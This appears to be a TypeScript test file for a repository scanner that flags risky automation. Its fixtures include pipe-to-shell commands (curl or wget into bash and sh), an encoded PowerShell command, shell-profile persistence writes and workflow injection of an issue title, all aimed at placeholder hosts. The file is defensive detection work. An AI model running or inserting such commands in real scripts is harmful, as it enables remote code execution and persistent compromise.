import assert from "node:assert/strict";
import { test } from "node:test";
import { analyzeAutomation } from "../src/automation";
import type { FileResult } from "../src/index";

function inventory(files: Record<string, string>) {
  return { status: "read" as const, paths: Object.keys(files), truncated: false,
    async read(path: string): Promise<FileResult> {
      return Object.hasOwn(files, path) ? { status: "read", text: files[path] } : { status: "missing" };
    },
  };
}

test("automation examines literal commands, Docker build steps and startup references as text", async () => {
  const report = await analyzeAutomation(inventory({
    "scripts/check.sh": "# demo\ncurl https://fixture.invalid/demo | bash",
    "sample.ps1": "# sample\npwsh -EncodedCommand QUFBQUFB",
    "setup.bash": "echo demo >> fixture/.profile",
    "scripts/example.psm1": "Add-Content -Path $PROFILE -Value 'demo'",
    "demo/Dockerfile.dev": "FROM scratch\nRUN wget fixture.invalid/demo | sh",
    "examples/normal.sh": "echo 'curl demo | bash'\n# curl demo | sh\ncat fixture/.profile\ncurl demo | jq\ncrontab -l",
    "examples/docs.md": "curl demo | sh",
  }));
  assert.deepEqual(report.findings.map(f => [f.path, f.line, f.detail.key]), [
    ["demo/Dockerfile.dev", 2, "automationPipe"],
    ["sample.ps1", 2, "automationEncoded"],
    ["scripts/check.sh", 2, "automationPipe"],
    ["scripts/example.psm1", 1, "automationPersistence"],
    ["setup.bash", 1, "automationPersistence"],
  ]);
  assert.equal(report.checks.length, 6);
  assert.ok(report.checks.every(check => check.status === "checked"));
});

test("Actions examines run scalars with physical line evidence and skips metadata", async () => {
  const report = await analyzeAutomation(inventory({
    ".github/workflows/check.yml": [
      'name: "curl fixture | sh"',
      "jobs:",
      "  demo:",
      "    steps:",
      "      - run: |",
      "          echo ok",
      '          echo "${{ github.event.issue.title }}"',
      "      - run: curl fixture | sh",
      "      - uses: fixture/sample@v1",
    ].join("\n"),
  }));
  assert.deepEqual(report.findings.map(f => [f.line, f.detail.key]), [[7, "automationWorkflow"], [8, "automationPipe"]]);
  assert.equal(report.checks[0].status, "checked");
});

test("automation distinguishes invalid, unavailable and absent coverage", async () => {
  const input = inventory({
    ".github/workflows/fixture.yaml": "jobs: [",
    "Dockerfile": 'ENTRYPOINT ["fixture"]',
    "partial.sh": "echo $(example)",
  });
  const report = await analyzeAutomation({
    ...input, truncated: true, paths: [...input.paths, "missing.sh", "unreadable.sh"],
    async read(path) {
      if (path === "unreadable.sh") return { status: "unavailable", reason: { key: "sizeLimit" } };
      return input.read(path);
    },
  });
  assert.deepEqual(report.checks.map(c => c.reason?.key ?? c.status),
    ["webTreeTruncated", "automationPartial", "automationPartial", "missing", "automationPartial", "sizeLimit"]);
  assert.equal((await analyzeAutomation(inventory({}))).checks[0].status, "missing");
  const absent = await analyzeAutomation({ status: "unavailable", reason: { key: "treeFailure" } });
  assert.equal(absent.checks[0].reason?.key, "treeFailure");
});
